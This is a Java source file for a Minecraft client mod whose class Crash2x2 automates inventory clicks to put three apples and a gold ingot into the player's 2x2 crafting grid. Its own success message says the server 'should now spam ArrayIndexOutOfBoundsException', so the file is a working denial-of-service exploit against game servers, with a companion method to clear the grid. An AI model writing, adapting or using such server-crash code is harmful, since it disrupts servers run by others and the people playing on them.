package com.astralupx;

import net.minecraft.ChatFormatting;
import net.minecraft.client.Minecraft;
import net.minecraft.client.player.LocalPlayer;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.inventory.InventoryMenu;
import net.minecraft.world.item.Item;
import net.minecraft.world.item.Items;

public final class Crash2x2 {
	private Crash2x2() {
	}

	public static String place(Minecraft mc) {
		LocalPlayer p = mc.player;
		if (p == null || mc.gameMode == null) {
			return "";
		}
		if (!(p.containerMenu instanceof InventoryMenu)) {
			return Feedback.send(mc, "close any open container first", ChatFormatting.RED);
		}
		if (!p.containerMenu.getCarried().isEmpty()) {
			return Feedback.send(mc, "cursor must be empty", ChatFormatting.RED);
		}
		for (int slot = 1; slot <= 4; slot++) {
			if (!p.inventoryMenu.getSlot(slot).getItem().isEmpty()) {
				return Feedback.send(mc, "2x2 grid is not empty - clear it first", ChatFormatting.RED);
			}
		}
		if (countMenuItems(p, Items.APPLE) < 3 || countMenuItems(p, Items.GOLD_INGOT) < 1) {
			return Feedback.send(mc, "need 3x APPLE + 1x GOLD_INGOT in inventory", ChatFormatting.RED);
		}
		for (int target : new int[]{1, 2, 3}) {
			if (!placeOne(mc, p, Items.APPLE, target)) {
				return Feedback.send(mc, "failed placing apple", ChatFormatting.RED);
			}
		}
		if (!placeOne(mc, p, Items.GOLD_INGOT, 4)) {
			return Feedback.send(mc, "failed placing gold ingot", ChatFormatting.RED);
		}
		return Feedback.send(mc, "2x2 pattern placed - server should now spam ArrayIndexOutOfBoundsException", ChatFormatting.GREEN);
	}

	public static String clear(Minecraft mc) {
		LocalPlayer p = mc.player;
		if (p == null || mc.gameMode == null) {
			return "";
		}
		if (!(p.containerMenu instanceof InventoryMenu)) {
			return Feedback.send(mc, "close any open container first", ChatFormatting.RED);
		}
		if (!p.containerMenu.getCarried().isEmpty()) {
			return Feedback.send(mc, "cursor must be empty", ChatFormatting.RED);
		}
		int moved = 0;
		for (int slot = 1; slot <= 4; slot++) {
			if (p.inventoryMenu.getSlot(slot).getItem().isEmpty()) {
				continue;
			}
			int free = findEmptyInventorySlot(p);
			if (free < 0) {
				return Feedback.send(mc, "inventory is full", ChatFormatting.RED);
			}
			click(mc, p, slot, 0);
			click(mc, p, free, 0);
			moved++;
		}
		return Feedback.send(mc, "cleared " + moved + " grid slot(s)", ChatFormatting.GRAY);
	}

	private static boolean placeOne(Minecraft mc, LocalPlayer p, Item item, int gridSlot) {
		int source = findMenuSlot(p, item);
		if (source < 0) {
			return false;
		}
		click(mc, p, source, 0);
		click(mc, p, gridSlot, 1);
		if (!p.containerMenu.getCarried().isEmpty()) {
			click(mc, p, source, 0);
		}
		return !p.inventoryMenu.getSlot(gridSlot).getItem().isEmpty();
	}

	private static void click(Minecraft mc, LocalPlayer p, int slot, int button) {
		mc.gameMode.handleInventoryMouseClick(p.inventoryMenu.containerId, slot, button, ClickType.PICKUP, p);
	}

	private static int findMenuSlot(LocalPlayer p, Item item) {
		for (int slot = 9; slot <= 44; slot++) {
			if (p.inventoryMenu.getSlot(slot).getItem().is(item)) {
				return slot;
			}
		}
		return -1;
	}

	private static int findEmptyInventorySlot(LocalPlayer p) {
		for (int slot = 9; slot <= 44; slot++) {
			if (p.inventoryMenu.getSlot(slot).getItem().isEmpty()) {
				return slot;
			}
		}
		return -1;
	}

	private static int countMenuItems(LocalPlayer p, Item item) {
		int total = 0;
		for (int slot = 9; slot <= 44; slot++) {
			var stack = p.inventoryMenu.getSlot(slot).getItem();
			if (stack.is(item)) {
				total += stack.getCount();
			}
		}
		return total;
	}
}
